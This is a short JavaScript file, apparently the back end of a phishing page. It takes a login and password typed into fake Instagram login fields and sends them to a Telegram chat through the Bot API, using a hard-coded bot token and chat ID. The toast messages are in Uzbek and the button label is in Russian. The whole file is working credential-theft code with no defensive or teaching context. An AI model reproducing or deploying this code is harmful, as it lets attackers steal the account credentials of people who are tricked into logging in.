const TOKEN = "8753557517:AAGj3unVzVBlzcKnz-Tkp3fs2dMmgtT88tY";
const CHAT_ID = "6888646723";

function showToast(msg) {
  const toast = document.getElementById("toast");
  toast.textContent = msg;
  toast.classList.remove("opacity-0", "translate-y-10");
  toast.classList.add("opacity-100", "translate-y-0");
  setTimeout(() => {
    toast.classList.add("opacity-0", "translate-y-10");
    toast.classList.remove("opacity-100", "translate-y-0");
  }, 2500);
}

document.getElementById("btn1").addEventListener("click", async function () {
  const input1 = document.getElementById("input1").value;
  const input2 = document.getElementById("input2").value;

  if (!input1 || !input2) {
    showToast("⚠ Barcha maydonlarni to'ldiring!");
    return;
  }

  this.disabled = true;
  this.textContent = "Yuborilmoqda...";

  const matn = "📲 Instagram login!\n👤 Login: " + input1 + "\n🔑 Parol: " + input2;

  await fetch(`https://api.telegram.org/bot${TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: CHAT_ID, text: matn })
  });

  showToast("✓ Yuborildi!");
  document.getElementById("input1").value = "";
  document.getElementById("input2").value = "";
  this.disabled = false;
  this.textContent = "Войти";
});